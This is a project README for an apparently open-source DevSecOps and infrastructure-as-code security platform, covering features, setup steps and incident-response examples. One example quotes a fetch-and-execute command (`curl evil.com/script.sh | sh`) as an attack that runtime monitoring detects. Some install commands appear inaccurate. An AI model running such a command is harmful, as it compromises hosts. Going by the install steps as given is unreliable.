# 🔒 Enterprise DevSecOps Pipeline & Infrastructure as Code (IaC) Security Platform

[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](https://opensource.org/licenses/MIT)
[![GitHub Stars](https://img.shields.io/github/stars/shadownebulax8/DevSecOps-Pipeline-IaC-Security)](https://github.com/shadownebulax8/DevSecOps-Pipeline-IaC-Security/stargazers)
[![GitHub Forks](https://img.shields.io/github/forks/shadownebulax8/DevSecOps-Pipeline-IaC-Security)](https://github.com/shadownebulax8/DevSecOps-Pipeline-IaC-Security/network/members)
[![GitHub Issues](https://img.shields.io/github/issues/shadownebulax8/DevSecOps-Pipeline-IaC-Security)](https://github.com/shadownebulax8/DevSecOps-Pipeline-IaC-Security/issues)
[![GitHub Pull Requests](https://img.shields.io/github/issues-pr/shadownebulax8/DevSecOps-Pipeline-IaC-Security)](https://github.com/shadownebulax8/DevSecOps-Pipeline-IaC-Security/pulls)

> **⚠️ WARNING: This system is designed for authorized security professionals only. Unauthorized use is strictly prohibited and may violate local, national, and international laws.**

<div align="center">
  <img src="assets/banners/banner_main.txt" alt="DevSecOps Banner" width="100%">
</div>

## 🎯 Overview

This is an **enterprise-grade DevSecOps platform** that integrates security throughout the entire software development lifecycle. Inspired by the security practices of industry leaders like Netflix, Uber, and Google, this platform implements a comprehensive "Shift Left" security approach with automated remediation, zero-trust principles, and continuous monitoring.

The platform combines **Infrastructure as Code (IaC) security**, **container security**, **application security**, **secrets management**, and **runtime protection** into a single, cohesive system designed for maximum security with minimal operational overhead.

## 🏗️ Architecture

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                           DEVELOPER WORKFLOW                                │
│                                                                             │
│  CODE → [PRE-COMMIT] → [BUILD] → [TEST] → [SECURITY SCAN] → [DEPLOY]       │
│                                                                             │
└───────────────────┬─────────────────────────────────────────────────────────┘
                    ▼
┌─────────────────────────────────────────────────────────────────────────────┐
│                           SECURITY ORCHESTRATION                            │
│                                                                             │
│  [OPA POLICIES] → [SOAR PLAYBOOKS] → [CHATOPS ALERTS] → [AUTO REMEDIATION]  │
│                                                                             │
└───────────────────┬─────────────────────────────────────────────────────────┘
                    ▼
┌─────────────────────────────────────────────────────────────────────────────┐
│                           RUNTIME PROTECTION                                │
│                                                                             │
│  [MONITORING] → [DYNAMIC ANALYSIS] → [BEHAVIORAL ANALYSIS] → [FORENSICS]   │
│                                                                             │
└───────────────────┴─────────────────────────────────────────────────────────┘
                    ▼
┌─────────────────────────────────────────────────────────────────────────────┐
│                           INFRASTRUCTURE LAYER                              │
│                                                                             │
│  [IaC] → [SECRETS] → [NETWORK] → [COMPLIANCE] → [AUDIT TRAIL]              │
│                                                                             │
└─────────────────────────────────────────────────────────────────────────────┘
```

## 🔑 Key Features & Core Benefits

### 🛡️ **Shift Left Security (Pre-Commit)**
- **Automated Security Scanning** in pre-commit hooks
- **SAST/DAST/IAST** integration with multiple scanners
- **Dependency scanning** with SBOM generation
- **Secrets detection** before code commits
- **IaC validation** with Checkov, TFSec, and custom policies

### 🏭 **Build & Artifact Hardening**
- **Secure multi-stage builds** with non-root users
- **SBOM generation** using Syft
- **SLSA provenance** generation for supply chain security
- **Container image signing** with Cosign (Keyless & Key-based)
- **Vulnerability scanning** with Trivy, Grype, and Snyk
- **Base image hardening** with CIS benchmarks

### 🔐 **Zero Trust Framework**
- **Image signature verification** before deployment
- **Policy enforcement** with Open Policy Agent (OPA)
- **Admission control** for Kubernetes clusters
- **Runtime policy enforcement** with Falco/Tetragon
- **Just-in-time (JIT) access** principles

### 🚀 **Deployment & Runtime Monitoring**
- **Blue/Green and Canary deployments** with ArgoCD/Flux
- **Dynamic application security testing (DAST)** in staging
- **Runtime application self-protection (RASP)**
- **Behavioral analysis** with machine learning anomalies
- **File integrity monitoring** (FIM)
- **System call monitoring** with eBPF

### 🔄 **Automated Remediation & SOAR**
- **Pre-built playbooks** for common attack vectors
- **Automatic isolation** of compromised workloads
- **Automatic patching** and rollback capabilities
- **Threat intelligence integration** with MISP/OTX
- **Forensic data collection** and preservation
- **Auto-ticketing** with Jira/ServiceNow

### 🤖 **Custom Rego Policies (OPA)**
- **Granular policy control** for Kubernetes resources
- **Image security policies** (no root, no privileged, etc.)
- **Network policy enforcement**
- **Resource quota enforcement**
- **Custom audit logging**
- **Admission webhook integration**

### 💬 **ChatOps Alerts Engine**
- **Multi-platform support** (Slack, Teams, Discord, Rocket.Chat)
- **Rich message formatting** with actionable buttons
- **Rate limiting** to prevent alert fatigue
- **Escalation policies** based on severity
- **Integration with existing chatops tools**
- **Customizable templates** for different alert types

### 🔐 **Secure Secret Injection**
- **Multi-cloud secret manager support** (AWS, Azure, GCP, Vault)
- **Dynamic secret generation** with rotation
- **Just-in-time (JIT) secret access**
- **Secret scanning** in repositories and builds
- **Zero-trust secret delivery** with short-lived tokens
- **Audit logging** of all secret access

## 🛠️ Prerequisites & Requirements

### Software Dependencies
| Tool | Version | Purpose |
|------|---------|---------|
| Docker | 20.10+ | Container runtime |
| Docker Compose | v2.0+ | Multi-container orchestration |
| kubectl | v1.25+ | Kubernetes CLI |
| helm | v3.0+ | Kubernetes package manager |
| terraform | v1.5.0+ | Infrastructure as Code |
| terragrunt | v0.40.0+ | Terraform wrapper |
| python | 3.11+ | Scripting and automation |
| go | 1.20+ | Binary compilation |
| nodejs | 18.x+ | JavaScript/TypeScript |
| jq | 1.6+ | JSON processing |
| yq | 4.0+ | YAML processing |
| curl | 7.0+ | HTTP transfers |
| git | 2.30+ | Version control |

### Security Tools
| Tool | Version | Purpose |
|------|---------|---------|
| trivy | 0.38.0+ | Container/FS vulnerability scanning |
| grype | 0.60.0+ | Vulnerability scanning |
| syft | 0.140.0+ | SBOM generation |
| cosign | 2.0.0+ | Container signing |
| slsa-verifier | 0.2.0+ | SLSA verification |
| checkov | 3.1.0+ | IaC scanning |
| tfsec | 1.2.0+ | Terraform security scanning |
| bandit | 1.7.5+ | Python security linting |
| safety | 2.0.0+ | Python dependency checking |
| semgrep | 1.0.0+ | Multi-language SAST |
| opa | 0.50.0+ | Policy engine |
| kubeconform | 0.4.0+ | Kubernetes validation |
| falco | 0.35.0+ | Runtime security |
| tetragon | 0.8.0+ | eBPF security observability |
| vault | 1.12.0+ | Secrets management |
| aws-cli | 2.0.0+ | AWS CLI |
| azure-cli | 2.0.0+ | Azure CLI |
| gcloud | 4.0.0+ | Google Cloud SDK |

### Cloud Provider Accounts
- **AWS** (Optional): For AWS-specific services
- **Azure** (Optional): For Azure-specific services  
- **GCP** (Optional): For GCP-specific services
- **Kubernetes Cluster**: Any CNCF-certified cluster (EKS, AKS, GKE, etc.)
- **Container Registry**: Docker Hub, ECR, ACR, GCR, Harbor, etc.

### Infrastructure Requirements
- **Minimum 4 vCPUs** and **8GB RAM** for control plane
- **Minimum 16GB RAM** for worker nodes (recommended 32GB+)
- **Minimum 100GB SSD storage** per node
- **Load balancer** for external access
- **Private network** for internal communications
- **Backup storage** for etcd and application data

## 📦 Installation & Configuration Guide

### Step 1: Clone the Repository
```bash
git clone https://github.com/shadownebulax8/DevSecOps-Pipeline-IaC-Security.git
cd DevSecOps-Pipeline-IaC-Security
```

### Step 2: Install Dependencies
#### Using the provided setup script (Recommended)
```bash
chmod +x scripts/setup.sh
./scripts/setup.sh
```

#### Manual Installation
```bash
# Install Python dependencies
pip install -r requirements.txt

# Install Go dependencies
go install github.com/aquasecurity/trivy@latest
go install github.com/anchore/grype@latest
go install github.com/anchore/syft@latest
go install github.com/sigstore/cosign/v2@latest
go install github.com/open-policy-agent/opa@latest
go install github.com/google/go-cmp/cmp@latest

# Install Node.js dependencies
npm install -g semgrep
npm install -g yaml-language-server
```

### Step 3: Configure Environment Variables
Create a `.env` file from the template:
```bash
cp .env.example .env
# Edit .env with your configuration
```

Example `.env` file:
```bash
# Cloud Provider Credentials
AWS_ACCESS_KEY_ID=your_aws_access_key
AWS_SECRET_ACCESS_KEY=your_aws_secret_key
AWS_DEFAULT_REGION=us-east-1

AZURE_SUBSCRIPTION_ID=your_azure_subscription_id
AZURE_TENANT_ID=your_azure_tenant_id
AZURE_CLIENT_ID=your_azure_client_id
AZURE_CLIENT_SECRET=your_azure_client_secret

GCP_PROJECT_ID=your_gcp_project_id
GOOGLE_APPLICATION_CREDENTIALS=path/to/gcp/key.json

# Vault Configuration
VAULT_ADDR=https://vault.yourcompany.com:8200
VAULT_ROOT_TOKEN=your_vault_root_token

# Container Registry
REGISTRY=your-registry.example.com
REGISTRY_USERNAME=your_username
REGISTRY_PASSWORD=your_password

# ChatOps Notifications
SLACK_WEBHOOK_URL=https://hooks.slack.com/services/YOUR/SLACK/WEBHOOK
TEAMS_WEBHOOK_URL=https://yourcompany.webhook.office.com/webhookb2/...
DISCORD_WEBHOOK_URL=https://discord.com/api/webhooks/YOUR/DISCORD/WEBHOOK

# Security Scanning
TRIVY_DB_REPO=https://aquasecurity.github.io/trivy-db
TRIVY_IGNORE_UNFIXED=true
TRIVY_SEVERITY=CRITICAL,HIGH

# OPA Configuration
OPA_BUNDLE=true
OPA_LOG_LEVEL=info
OPA_ADMISSION_CONTROL=true

# Kubernetes
KUBECONFIG=~/.kube/config
KUBE_NAMESPACE=devsecops
```

### Step 4: Initialize Infrastructure
```bash
# Initialize Terraform
cd infrastructure/terraform
terraform init

# Validate configuration
terraform validate

# Plan changes
terraform plan -var-file=../environments/dev.tfvars

# Apply changes (review plan first!)
terraform apply -var-file=../environments/dev.tfvars
```

### Step 5: Configure Pre-commit Hooks
```bash
# Install pre-commit framework
pip install pre-commit

# Install hooks
pre-commit install

# Install commit-msg hook
pre-commit install --hook-type commit-msg

# Run all hooks on existing code
pre-commit run --all-files
```

### Step 6: Set Up Monitoring Stack
```bash
# Deploy monitoring stack (Prometheus, Grafana, Loki, etc.)
cd monitoring
./deploy-monitoring.sh

# Verify deployment
kubectl get pods -n monitoring
```

### Step 7: Configure SOAR Playbooks
```bash
# Initialize SOAR database
cd soar
./init-soar.sh

# Load default playbooks
./load-playbooks.sh

# Test playbook execution
./test-playbook.sh vulnerability_response
```

### Step 8: Deploy Sample Application
```bash
# Deploy the sample application to test the pipeline
cd deployment
./deploy-sample.sh

# Verify deployment
kubectl get pods -n production
```

### Step 9: Configure Alerting
```bash
# Test alerting mechanisms
cd chatops
./test-alerts.sh

# Verify webhook connections
./verify-webhooks.sh
```

### Step 10: Enable Secret Management
```bash
# Initialize secret stores
cd secrets
./init-secrets.sh

# Test secret injection
./test-secret-injection.sh

# Verify secret rotation
./test-secret-rotation.sh
```

## 🚀 Usage & Implementation Examples

### Example 1: Secure CI/CD Pipeline Execution
```bash
# Developer makes changes and commits
git checkout -b feature/new-service
# ... make changes ...
git add .
git commit -m "feat: add new service"

# Pre-commit hooks automatically run:
# - Terraform fmt/validate
# - Checkov IaC scanning
# - Trivy filesystem scanning
# - Bandit security linting
# - Secret detection
# - Dependency vulnerability scanning

# Push to remote triggers GitHub Actions:
git push origin feature/new-service

# GitHub Actions workflow:
# 1. Security scan stage (SAST, SCA, IaC, Container)
# 2. Test stage (unit/integration tests)
# 3. Build stage (secure multi-stage build)
# 4. Sign stage (image signing with cosign)
# 5. Deploy stage (to staging with verification)
# 6. Promote stage (manual approval to production)
```

### Example 2: Vulnerability Detection & Automated Response
```bash
# During build, Trivy detects CVE-2023-1234 in nginx:1.25.0
# SOAR playbook automatically triggers:
# 1. Vulnerability validation (reduce false positives)
# 2. Asset context gathering (identify affected services)
# 3. Impact assessment (business risk analysis)
# 4. Automatic isolation (network segmentation)
# 5. Traffic blocking (WAF rule creation)
# 6. Patch application (automatic upgrade to nginx:1.25.1)
# 7. Verification (re-scan to confirm fix)
# 8. Service restoration (remove isolation)
# 9. Incident report generation (auto-ticket creation)
# 10. Post-mortem scheduling (blameless review)
```

### Example 3: Runtime Threat Detection & Response
```bash
# Falco detects suspicious system call:
#   - Process: shell (pid=1234) 
#   - Action: spawn shell (execve)
#   - User: www-data (unexpected)
#   - Container: nginx-ingress-controller
#   - Command: /bin/sh -c "curl evil.com/script.sh | sh"

# Automated response:
# 1. Alert sent to SecOps team via Slack/Teams
# 2. Container isolated from network
# 3. Forensic data collected (memory dump, logs)
# 4. Process terminated (SIGKILL)
# 5. Node drained from Kubernetes
# 6. New clean instance scheduled
# 7. Incident ticket created in Jira
# 8. Threat intelligence checked (URL/IP reputation)
# 9. Blocklist updated in firewall/WAF
# 10. Post-incident analysis scheduled
```

### Example 4: Zero Trust Secret Access
```bash
# Application needs database credentials
# 1. Application presents JWT to Vault
# 2. Vault validates JWT against OIDC provider
# 3. Vault checks group membership in LDAP
# 4. Vault verifies device certificate
# 5. Vault checks time-of-day restrictions
# 6. Vault checks IP address allowlist
# 7. Vault generates dynamic DB credentials (TTL: 5min)
# 8. Application receives credentials via sidecar
# 9. Application uses credentials to connect to DB
# 10. After 5min, credentials automatically revoked
# 11. Access attempt logged to SIEM
# 12. Any misuse triggers immediate alert
```

### Example 5: Compliance Automation
```bash
# Daily compliance check runs:
# 1. OPA evaluates CIS Kubernetes Benchmark
# 2. Checks for privileged containers
# 3. Verifies audit logging enabled
# 4. Confirms RBAC least privilege
# 5. Validates network policies
# 6. Checks etcd encryption
# 7. Validates image provenance
# 8. Checks admission controllers
# 9. Verifies pod security standards
# 10. Generates compliance report
# 11. Uploads to Archer/RSA Archer
# 12. Creates Jira tickets for violations
# 13. Sends executive summary to leadership
```

## 🧪 Testing the Installation

Run the built-in test suite to verify all components:
```bash
# Run all verification tests
./scripts/verify-installation.sh

# Or run specific component tests
./scripts/test-precommit.sh
./scripts/test-build.sh
./scripts/test-deployment.sh
./scripts/test-monitoring.sh
./scripts/test-soar.sh
./scripts/test-opa.sh
./scripts/test-chatops.sh
./scripts/test-secrets.sh
```

Each test script will:
1. Validate component installation
2. Test core functionality
3. Verify integrations
4. Report pass/fail status
5. Provide remediation guidance for failures

## 📚 Documentation

Comprehensive documentation is available in the `docs/` directory:

- [`docs/ARCHITECTURE.md`](docs/ARCHITECTURE.md) - Detailed system architecture
- [`docs/SECURITY-MODEL.md`](docs/SECURITY-MODEL.md) - Security model and threat assumptions
- [`docs/API-REFERENCE.md`](docs/API-REFERENCE.md) - REST API documentation
- [`docs/TROUBLESHOOTING.md`](docs/TROUBLESHOOTING.md) - Common issues and solutions
- [`docs/UPGRADE-GUIDE.md`](docs/UPGRADE-GUIDE.md) - Upgrade procedures
- [`docs/COMPLIANCE.md`](docs/COMPLIANCE.md) - Compliance framework mappings
- [`docs/CUSTOMIZATION.md`](docs/CUSTOMIZATION.md) - How to extend and customize
- [`docs/RUNBOOKS.md`](docs/RUNBOOKS.md) - Operational runbooks
- [`docs/GLossary.md`](docs/GLOSSARY.md) - Security terminology

## 🔒 Security Model & Assumptions

### Threat Model
- **External Attackers**: Internet-based threats attempting to breach perimeter
- **Internal Threats**: Malicious or compromised insiders with legitimate access
- **Supply Chain Attreats**: Compromised dependencies or build tools
- **Credential Theft**: Stolen passwords, keys, or tokens
- **Privilege Escalation**: Attempts to gain higher access levels
- **Lateral Movement**: Movement between systems after initial compromise
- **Data Exfiltration**: Unauthorized transfer of sensitive data
- **Denial of Service**: Attempts to disrupt service availability
- **Configuration Drift**: Unauthorized changes to secure configurations

### Trust Boundaries
1. **Developer Workspace**: Trusted but verified (pre-commit hooks)
2. **Build Environment**: Ephemeral and isolated (container-based)
3. **Artifact Registry**: Trusted but verified (signature verification)
4. **Deployment Pipeline**: Trusted but verified (policy enforcement)
5. **Runtime Environment**: Zero trust (continuous validation)
6. **Data Stores**: Encrypted at rest and in transit
7. **Network**: Micro-segmented with zero trust principles
8. **Identity**: Just-in-time access with MFA everywhere
9. **Audit Trail**: Cryptographically sealed and append-only

### Security Controls
- **Prevention**: Static analysis, policy enforcement, secure defaults
- **Detection**: Continuous monitoring, anomaly detection, threat intelligence
- **Response**: Automated containment, eradication, recovery
- **Recovery**: Backup/restore, rollback, disaster recovery
- **Governance**: Policy as code, compliance automation, audit trails

## 🤝 Contributing

We welcome contributions from the community! Please see our [CONTRIBUTING.md](CONTRIBUTING.md) for details on:

- Reporting issues
- Submitting pull requests
- Code review process
- Development setup
- Testing guidelines
- Documentation standards
- Code of conduct

## 📜 License

This project is licensed under the MIT License - see the [LICENSE](LICENSE) file for details.

## 🙏 Acknowledgments

- Inspired by the security practices of Netflix's Security Team
- Based on Google's BeyondCorp Zero Trust Architecture
- Influenced by Uber's Security Organization principles
- Built with ❤️ using open-source tools:
  - [Terraform](https://www.terraform.io/) by HashiCorp
  - [Trivy](https://github.com/aquasecurity/trivy) by Aqua Security
  - [OPA](https://www.openpolicyagent.org/) by CNCF
  - [Cosign](https://github.com/sigstore/cosign) by Sigstore
  - [Checkov](https://www.checkov.io/) by Bridgecrew
  - [Falco](https://falco.org/) by CNCF
  - [Syft](https://github.com/anchore/syft) by Anchore
  - [Grype](https://github.com/anchore/grype) by Anchore
  - [Vault](https://www.vaultproject.io/) by HashiCorp
  - [Kubernetes](https://kubernetes.io/) by CNCF

## ⚠️ Legal & Ethical Use Notice

**This security platform is designed for authorized use only.** By using this software, you agree to:

1. Use this system only on systems you own or have explicit authorization to test
2. Not use this system for illegal or unauthorized activities
3. Comply with all applicable laws, regulations, and organizational policies
4. Respect the privacy and rights of others
5. Use this system solely for legitimate security testing and defensive purposes
6. Accept full responsibility for your actions when using this software
7. Not hold the developers liable for any misuse of this software

**Unauthorized access to computer systems is illegal under:**
- Computer Fraud and Abuse Act (CFAA) in the United States
- Similar legislation in most countries worldwide
- May result in severe civil and criminal penalties

**Use responsibly and ethically.**

---

<div align="center">
  <strong>🔒 Enterprise DevSecOps Pipeline & Infrastructure as Code (IaC) Security Platform</strong><br>
  Built for security professionals who demand excellence<br>
  <em>"Security is not a product, but a process."</em> – Bruce Schneier
</div>